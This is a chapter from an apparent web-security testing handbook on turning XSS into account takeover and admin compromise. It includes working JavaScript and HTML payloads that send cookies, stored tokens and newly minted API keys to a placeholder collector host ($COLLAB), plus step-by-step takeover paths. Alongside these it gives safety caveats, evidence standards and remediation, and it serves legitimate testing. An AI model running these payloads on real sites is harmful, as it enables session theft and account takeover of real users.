# Chain 02 — XSS → Account Takeover, Session Abuse, and Worming

> **Chain class:** Code execution in a victim's browser → actions as the victim → account takeover/admin compromise · **Typical severity:** Medium (self-XSS) → High/Critical (stored, admin, mass) · **Related:** [vulns/03-xss.md](../vulns/03-xss.md) · [payloads/xss.md](../payloads/xss.md) · [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md) · [vulns/04-csrf.md](../vulns/04-csrf.md)

---

## TL;DR

XSS is code execution **in the victim's browser, on the target origin**. Impact is not "an alert box" — it is whatever the victim can do on that site:

```text
XSS (reflected/stored/DOM)
  → read page data/CSRF tokens/nonces
  → make authenticated same-origin API calls as the victim
  → change email/password/MFA, create API keys, add SSO/connected apps, invite users
  → read secrets/tokens exposed to JS
  → if victim is admin: approve payouts, add admins, poison content, access admin data
  → if stored/wormable: spreads to other users
```

Even with `HttpOnly` session cookies (which block `document.cookie` theft), XSS can **act as the victim** through same-origin `fetch` (cookies attached automatically), read CSRF tokens from the DOM/API, and pivot to ATO. Proof should always use an account you own or a lab; for stored/admin XSS, demonstrate the minimal same-origin action or callback, not real-user harm.

> **Safety:** Stored XSS and admin-targeted XSS can affect other users. Use your own test accounts, unique benign payload markers, and do not trigger actions on real users or perform destructive admin operations. When testing admin XSS via support tickets/profiles, prove script execution with a harmless callback/action and stop.

---

## 1. Preconditions and types

| XSS type | How it executes | Chain characteristics |
|---|---|---|
| **Reflected** | Payload in a link/form submitted by victim to the server and reflected | Needs victim interaction (link); can still steal session/act via same-origin fetch; good for phishing/spear-phishing |
| **Stored** | Payload persisted (profile, comment, ticket, file metadata, settings) and rendered to other users/admins | No interaction beyond viewing; fires for every viewer (admin bots, support); highest impact, worm potential |
| **DOM-based** | Client-side JS reads attacker-controlled source (`location`, `postMessage`, etc.) into a sink | Payload often not sent to server/logs; may need URL fragment (not sent to server) or `postMessage`; can bypass server-side filters |
| **Blind XSS** | Stored data rendered in admin panels/log viewers/support tools/email clients | Use OOB callbacks (`$COLLAB`) to confirm execution, then same-origin actions with care |
| **Self-XSS** | Victim pastes payload themselves | Low alone; chain with social engineering/CSRF to make victim trigger it |
| **mXSS / mutation** | Sanitizer mutation leads to execution later | Needs specific library/version; see [19](../vulns/19-prototype-pollution-client-side.md), [vulns/03-xss.md](../vulns/03-xss.md) |

### What XSS can access

- **DOM/page:** CSRF tokens, nonces, form values, API responses already rendered, hidden admin UI, data displayed to victim.
- **Cookies:** only non-`HttpOnly` cookies. Session cookies are usually `HttpOnly`; but remember-me tokens, analytics, CSRF cookies, feature flags, or custom cookies may be readable.
- **Storage:** `localStorage`, `sessionStorage`, `IndexedDB` (often where SPAs store JWTs/refresh tokens/API keys).
- **Network:** `fetch`/XHR to same-origin endpoints with victim cookies (`credentials: "same-origin"` default for same-origin fetch); CORS may limit reading cross-origin responses, but same-origin is unrestricted.
- **Browser APIs:** clipboard, geolocation/permissions (prompts), WebAuthn (requires a user gesture; no silent use), service worker registration (if allowed scope), WebSocket connections, postMessage to other windows.
- **Victim's identity/privileges:** whatever API endpoints and UI the victim can use (self-service → admin).

---

## 2. Chain map

```text
[1] Injection + execution confirmed (own account / lab)
        │
        ▼
[2] Foothold payload: prove script execution + exfil baseline
        │  (callback to $COLLAB with origin+marker, no secrets yet)
        ▼
[3] Recon in victim context (same-origin, no exfil of sensitive data)
        │  fetch("/api/me") / read meta CSRF / inspect localStorage keys / find admin endpoints
        ▼
[4] Action as victim (minimal, non-destructive)
        │  change own email? (careful) / create API token / disable MFA / add connected app / admin action
        ▼
[5] Persist / escalate / spread (only as required for proof)
        │  steal refresh token → offline access; add attacker SSO → persistent ATO; worm (do NOT run on real users)
        ▼
[6] Cleanup + report
```

For a legitimate test on your own account, steps 3–4 can use markers and revert changes. For a bug bounty, often proof = XSS execution + an action like adding an attacker-controlled email/OAuth link or reading non-public data from your own account; clarify with the program.

---

## 3. Step-by-step exploitation

### Step 1 — Confirm execution in the right context

- Reflected/stored: identify exact context (HTML text, attribute, JS string, URL attr, `<script>`, template literal, etc.) as in [vulns/03-xss.md](../vulns/03-xss.md). Use a unique marker payload (`alert('XSS-7f3a')` or `console.log`/DNS callback) to confirm.
- **Where does it execute?** Check origin in devtools. For stored XSS, ask: which pages render this input? Profile page (self), other users' views (comments/messages), admin panel (support tickets, user management, audit logs, reports), email templates, mobile app webviews, PDF generators.
- **Admin/blind paths:** usernames, support ticket subjects/bodies, file names, referral codes, address fields, invite messages, feedback forms, error logs, user-agent/referrer logs viewed in admin panels, CSV exports opened in spreadsheets? (CSV injection separate). Use a callback payload that also reports `document.domain`/URL path (encoded) to learn where it fires:
  ```html
  <script>
  new Image().src='https://$COLLAB/xss?d='+encodeURIComponent(location.origin+location.pathname)+'&c='+encodeURIComponent(document.cookie.slice(0,200));
  </script>
  ```
  Only capture what's needed; don't exfiltrate real session cookies/private data. For blind XSS, a marker/callback with origin/path is enough to prove execution.

### Step 2 — Same-origin actions without needing cookie theft (works with HttpOnly)

With `HttpOnly` cookies, `fetch("/api/...")` from the page still sends cookies.

**Read CSRF token + perform action** (adapt endpoints/fields from app recon):

```js
(async () => {
  // 1. Get CSRF token from a meta tag or an API response (app-specific)
  const csrf = document.querySelector('meta[name="csrf-token"]')?.content
            || (await (await fetch('/api/csrf')).json()).token;

  // 2. Perform a minimal same-origin action with victim's cookies
  const r = await fetch('/api/account/email', {
    method: 'POST',
    headers: {'Content-Type': 'application/json', 'X-CSRF-Token': csrf},
    body: JSON.stringify({email: 'attacker-test@$ATTACKER', current_password: '...'}) // current password may be required
  });
  // 3. Exfil only the result status (not sensitive data)
  new Image().src = 'https://$COLLAB/act?status=' + r.status;
})();
```

- If the action requires the current password (email/password change), XSS can't know it unless it's in the DOM/password manager autofill (browsers don't expose it directly). Look for actions that don't require re-auth: **API key/token creation**, **connected apps/OAuth linking**, **MFA disable** (if session-based), **invite user**, **change settings**, **admin actions if victim is admin**.
- Some apps require step-up auth for sensitive changes; XSS can still abuse anything the current session can do without step-up.

**Read tokens from storage/JS:**

```js
// SPA storing bearer token in localStorage/sessionStorage
const out = {};
for (const s of [localStorage, sessionStorage]) {
  for (let i = 0; i < s.length; i++) {
    const k = s.key(i);
    if (/token|jwt|access|refresh|api/i.test(k)) out[k] = s.getItem(k);
  }
}
new Image().src = 'https://$COLLAB/tok?d=' + encodeURIComponent(btoa(JSON.stringify(out)));
```

- Access tokens in JS-accessible storage are directly stealable; refresh tokens even more valuable (persistent access).
- Non-`HttpOnly` cookies via `document.cookie`; CSRF tokens; inline config with API keys; hidden admin routes/IDs in DOM/JS state.

**Read authenticated API data (for impact proof):**

```js
fetch('/api/me').then(r => r.json()).then(d => {
  new Image().src = 'https://$COLLAB/me?keys=' + encodeURIComponent(Object.keys(d).join(','));
});
```

Exfiltrating **PII of other users** or real secrets is harmful; for reports, show endpoint + response keys/redacted sample from your own test account or the victim's own data if you own the account (or bug bounty test accounts). For admin XSS, showing that the admin's page can call an admin-only endpoint (e.g., list users' emails) is impact; capture only a minimal redacted proof in coordination with program rules.

### Step 3 — Account takeover paths

**Path A: Token/session theft (when cookies/tokens are readable):**

```js
new Image().src = 'https://$COLLAB/c?c=' + encodeURIComponent(document.cookie);
```
- Non-HttpOnly session cookie, bearer token in `localStorage`, or refresh token → attacker replays token → ATO.
- Even `HttpOnly` may not help if the app also has a JS-readable access/refresh token, or XSS can use `fetch` to mint a new API token.

**Path B: Action-based ATO (works with HttpOnly + CSRF tokens available to page):**

1. **Create API key/PAT:** many apps allow creating a long-lived API token from settings. XSS calls the endpoint → token in response → exfil → attacker uses API as victim (persistent even after password change unless revoked).
2. **Change email to attacker-controlled address:** if no password/step-up required (or step-up is satisfied by session), XSS changes victim's email to `$ATTACKER` mailbox → attacker triggers password reset → resets password → ATO. Often requires password confirmation; check API behavior (maybe UI requires password but API doesn't).
3. **Disable MFA / remove second factor:** call MFA disable endpoint; then attacker logs in with known/compromised password (or resets). If password unknown, pair with email change. Check whether disable requires password/re-auth.
4. **Link attacker's OAuth/SSO identity / connected app:** call account linking endpoint or complete OAuth flow in popup; persistent ATO via attacker's IdP. Often overlooked; check CSRF/re-auth.
5. **Invite attacker's email as admin / change role (admin victim):** admin's XSS can invite attacker or promote attacker's account.
6. **Add webhook/integration/external forwarding rule:** e.g., email forwarding rule to `$ATTACKER`, payment payout account change, webhook to attacker endpoint. Persistent data theft.

**Path C: Admin XSS → full application compromise:**

- Admin panel XSS (stored in user content viewed by admin) can:
  - Create a new admin user / promote attacker's test account.
  - Read admin-only user data (emails, PII) — minimal proof only.
  - Approve payouts/refunds/orders (business impact).
  - Modify application settings, templates, or plugins → stored XSS for all users or RCE (if template/plugin features exist).
  - Export data to attacker-controlled destination.
- Blind XSS into admin panels is high value; use callbacks to detect and then carefully demonstrate one read-only admin action (e.g., `GET /admin/users` count) with program coordination.

**Path D: Stored XSS worming (do NOT run on real users):**

- If the XSS payload can post itself to other users via messaging/comments/invites/shares, it can spread. Research worms (e.g., historical social network worms) show scale impact. In authorized tests, prove the **capability** (e.g., one self-replicating action on your own second test account in a lab), not mass propagation. Never spam real users.

### Step 4 — Bypassing CSP / sanitizers when needed

- If the execution context is sanitized or CSP restricts scripts, see [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md):
  - JSONP endpoints on allowlisted script origins, AngularJS/library gadgets, `base-uri` injection, nonce reuse/predictable nonces, strict-dynamic gaps, CSP on error pages, `script-src` allowlisted CDNs with user uploads, same-origin JSONP/redirects.
  - Sanitizer bypasses (mXSS, DOMPurify version issues, DOM clobbering, prototype pollution gadgets — [vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md)).
- Cache poisoning can turn reflected XSS into stored XSS for all users ([vulns/17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md), [chains/06-request-smuggling-to-cache-poison.md](06-request-smuggling-to-cache-poison.md)).
- CSP may block `fetch` to external `$COLLAB` (`connect-src`); use allowed channels (`img-src` image beacon to allowlisted host/open redirect, `form-action`, DNS prefetch, top-level navigation) or report as constraint. For same-origin impact, CSP rarely blocks `fetch` to self.

### Step 5 — CSRF token and header hurdles

- Same-origin `fetch` runs with the page's JS privileges; CSRF tokens are designed to block cross-origin forms, **not** same-origin XSS. Read the token from DOM (`<meta name="csrf-token">`, hidden input, cookie) or call an endpoint that returns it.
- Custom headers (`X-Requested-With`, `X-CSRF-Token`) can be set by XSS; they are not a defense against XSS.
- Content-Type JSON is no barrier; XSS sends JSON.
- Clickjacking/UI prompts aren't needed; actions are automatic (single-request impact). Avoid triggering confirm dialogs / re-auth prompts; pick endpoints that don't require them.
- **What XSS cannot do easily:** bypass server-side authorization, read another origin's data, get `HttpOnly` cookies directly, bypass step-up re-auth tied to password/MFA (unless the re-auth window is already active in the session), or read password manager credentials. It also cannot directly access cross-origin iframes (SOP) unless same-origin/postMessage gaps exist.

---

## 4. Payload patterns for chains (adapt to target; own accounts/labs)

### 4.1 Execution proof with context

```html
<script>new Image().src='https://$COLLAB/x?o='+encodeURIComponent(location.origin)+'&p='+encodeURIComponent(location.pathname)+'&t='+Date.now()</script>
<img src=x onerror="new Image().src='https://$COLLAB/x?o='+encodeURIComponent(location.origin)">
<svg onload="fetch('https://$COLLAB/x?o='+encodeURIComponent(location.origin),{mode:'no-cors'})">
```

If `$COLLAB` is blocked by CSP or network, use a same-origin visible marker (e.g., `document.title='XSS-7f3a'`) and screenshot; or use an allowlisted external host/redirect.

### 4.2 CSRF-token-aware action helper (generic)

```js
(async () => {
  const meta = document.querySelector('meta[name="csrf-token"], meta[name="csrf_token"]');
  const token = meta ? meta.content : '';
  const headers = {'Content-Type': 'application/json'};
  if (token) headers['X-CSRF-Token'] = token;
  const res = await fetch('/api/account/api-keys', {method: 'POST', headers, body: JSON.stringify({name: 'xss-7f3a'})});
  const txt = await res.text();
  new Image().src = 'https://$COLLAB/r?status=' + res.status + '&len=' + txt.length + '&body=' + encodeURIComponent(txt.slice(0, 300));
})();
```

Adjust path/field names by inspecting the app's own API calls (devtools/JS bundles). Only capture the minimum (e.g., a newly created token for your own test account); never exfiltrate real user data.

### 4.3 API key exfil → persistent access

If the app lets users create personal access tokens:

```js
(async () => {
  const r = await fetch('/api/tokens', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: '{"name":"pwn"}'});
  const j = await r.json();
  new Image().src = 'https://$COLLAB/t?t=' + encodeURIComponent(j.token || JSON.stringify(j));
})();
```
Attacker uses the token from their own machine; token remains valid until revoked. In report, prove on your own test account that the endpoint creates a token usable from outside the browser, then delete/revoke it.

### 4.4 Email-change → reset → ATO (lab/own accounts)

1. On your own test account with XSS, call the email-change endpoint (no password required) to `$ATTACKER_MAIL`.
2. Confirm change; request password reset; receive token in your mailbox; set new password; log in as the account.
3. In a real attack, the victim wouldn't approve; the XSS performs it silently. Report with your own account evidence and revert.

### 4.5 Connected app / OAuth link (CSRF-token + redirect flow)

Complex flows (OAuth linking) may need popups/redirects and may have CSRF/state checks. Check if the linking endpoint requires password/re-auth or accepts a direct POST/callback with attacker code; if a popup is needed, XSS can open a popup (browsers may block popups without user gesture, but `window.open` in direct script sometimes allowed; test). Simpler persistent paths (API token, email change, MFA disable) are usually easier.

### 4.6 Admin XSS minimal proof

If XSS fires in admin context:
```js
// Read-only proof of admin capability: call an admin endpoint and exfil only counts/keys (not user data)
fetch('/api/admin/users?limit=1').then(r => r.json()).then(j => {
  new Image().src = 'https://$COLLAB/admin?status=' + r.status + '&keys=' + encodeURIComponent(Object.keys(j).join(','));
});
```
For report, show admin endpoint response indicates admin access (e.g., 200 with admin fields) using minimal redacted data; coordinate with program before accessing PII.

---

## 5. Evidence standard

- **Execution proof:** raw request/response showing payload stored/reflected, browser screenshot/console/callback log showing execution on target origin. Include CSP/headers context.
- **Impact proof:** exact same-origin request(s) executed, resulting state change (e.g., API token created and its prefix/length, email changed on your own account, MFA disabled, admin endpoint response keys), and how the attacker would use it.
- **Preconditions:** victim role (user/admin), interaction needed (none for stored; link for reflected), cookie flags/CSRF controls, CSP/sanitizer.
- **No real-user data:** redact PII, tokens, cookies; use own test accounts; note what you did **not** do (no worm, no mass action, no real-user access).
- **Cleanup:** delete created tokens, revert email/role/settings, remove stored payload content (if possible; note if a ticket/comment remains for the owner to clean), close callbacks.

---

## 6. Severity guidance

| Scenario | Typical severity |
|---|---|
| Reflected XSS requiring victim to click a crafted link, no sensitive action/session data | Medium (higher if login/admin context or bypasses) |
| Reflected XSS with token theft or account actions, needs victim interaction | High |
| Stored XSS on a page viewed by other users (no admin) | High |
| Stored XSS executed in admin/support panel (blind or visible) | Critical (often admin/ATO/data access) |
| DOM XSS with session token in localStorage or API token creation | High |
| XSS requiring non-default browser/user interaction or self-XSS | Low/Medium; chain to raise |
| XSS on login page or pre-auth with session fixation/ATO path | High |
| Mass stored XSS/cache-poisoned XSS | Critical |

Always explain impact with the actual victim privileges and what the chain demonstrated; "alert(1)" alone is not a severity justification.

---

## 7. Remediation

### Primary

1. **Context-aware output encoding** for all untrusted data: HTML entity encoding in HTML text/attributes, JS string encoding in scripts, URL encoding in URL attributes, CSS encoding in styles, plus correct quoting of attributes. Use framework auto-escaping and never concatenate untrusted data into HTML/JS.
2. **Safe DOM APIs:** avoid `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, string timers, jQuery `.html()`/`.append()` with untrusted data; use `textContent`/safe DOM construction and validate URL schemes (`http/https` only for links; no `javascript:`/`data:` unless tightly controlled).
3. **Sanitize rich HTML** with a maintained library (DOMPurify) and strict allowlist (`id`/`name` protections, forbid `style` if unnecessary, validate URL schemes); keep it updated against mXSS/clobbering bypasses. Remove HTML authoring where not needed.
4. **Strict CSP** with nonces/hashes (`script-src 'nonce-...' 'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`, `frame-ancestors 'none'`), Trusted Types, no `unsafe-inline`/`unsafe-eval`. CSP is defense-in-depth, not a substitute for encoding (see [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)).
5. **Session hardening:** `HttpOnly`, `Secure`, `SameSite=Lax/Strict`, `__Host-` cookies for sessions; avoid storing long-lived tokens in localStorage (prefer HttpOnly cookies with CSRF defenses); short-lived access tokens + rotation/revocation; clear tokens on logout.

### Defense in depth for XSS impact

- **Step-up authentication** for sensitive actions (email change, password change, MFA disable, API token creation, OAuth linking, payout changes): require current password/WebAuthn/MFA, not just session cookie. Server-side re-auth defeats XSS-driven actions even if XSS executes.
- **CSRF tokens** remain useful against CSRF but not XSS; don't treat them as XSS mitigation.
- **Rate limits/audit alerts** on API key creation, email changes, MFA changes, new admin creation; notify user via email and allow revocation.
- **API token scoping/expiry** and display/revoke UI; limit token creation to step-up sessions where possible.
- **Admin panel isolation:** separate origin/domain for admin (so user-content XSS on main origin can't reach admin APIs/cookies), strict CSP, no rendering of untrusted HTML in admin views (escape everything, sandbox previews), email/notification sanitization. Use different domain (e.g., `admin.example.net`) not just subdomain if cookies are domain-scoped? Subdomains share cookies if `Domain=.example.com`; separate registrable domain is stronger.
- **Trusted Types + sanitizer review**, framework updates, SRI for third-party scripts, restrict script sources to needed hosts; avoid JSONP endpoints and user-upload script hosting.
- **Test coverage:** XSS regression tests, CSP report monitoring, sanitizer tests, DOM Invader/manual review, bug bounty program.

---

## 8. Checklist

- [ ] Confirmed XSS with unique marker on target origin (raw response + browser/callback evidence)
- [ ] Identified all contexts where stored input renders (profile, other users, admin/support panels, emails/PDFs)
- [ ] Checked cookie flags (`HttpOnly`/`SameSite`), token storage (`localStorage`/`sessionStorage`), CSP, sanitizer
- [ ] Tested same-origin actions with victim-equivalent session: CSRF token read, API token creation, email/MFA changes, connected apps, admin endpoints (own accounts/lab)
- [ ] Demonstrated attacker usability of resulting access (e.g., token works from outside, changed email leads to reset) on own account
- [ ] Admin XSS: confirmed execution via blind callback and demonstrated minimal read-only admin capability; no real-user data exfiltrated
- [ ] Did not run worming/mass actions; stored payload markers only on own test accounts/lab; coordinated with program
- [ ] Captured redacted evidence: request, payload, execution proof, action proof, impact mapping
- [ ] Cleanup: revoked test tokens, reverted profile/email/role/MFA/settings changes, removed test content
- [ ] Report includes entry point, victim profile, CSP/controls, validated chain (confirmed vs potential), severity reasoning, and encoding/CSP/step-up remediation

---

## 9. References

- [vulns/03-xss.md](../vulns/03-xss.md), [payloads/xss.md](../payloads/xss.md), [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)
- [vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md) — DOM XSS, DOM clobbering, postMessage, CSP/Trusted Types
- [vulns/17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md) — stored XSS via cache poisoning
- [vulns/14-auth-session-jwt-oauth-saml.md](../vulns/14-auth-session-jwt-oauth-saml.md) — session/JWT/OAuth mechanics
- OWASP XSS Prevention Cheat Sheet, DOM XSS Prevention Cheat Sheet, Content Security Policy Cheat Sheet, Session Management Cheat Sheet
- PortSwigger Web Security Academy XSS labs, CSP labs, DOM Invader docs; "XSS to ATO" bug bounty write-ups (generic patterns).
- Trusted Types, DOMPurify docs/advisories.

**Next chain:** [03 SQLi → RCE](03-sqli-to-rce.md) · [00 Chain engineering](00-chain-engineering.md) · [Checklist: web app](../checklists/web-app.md)
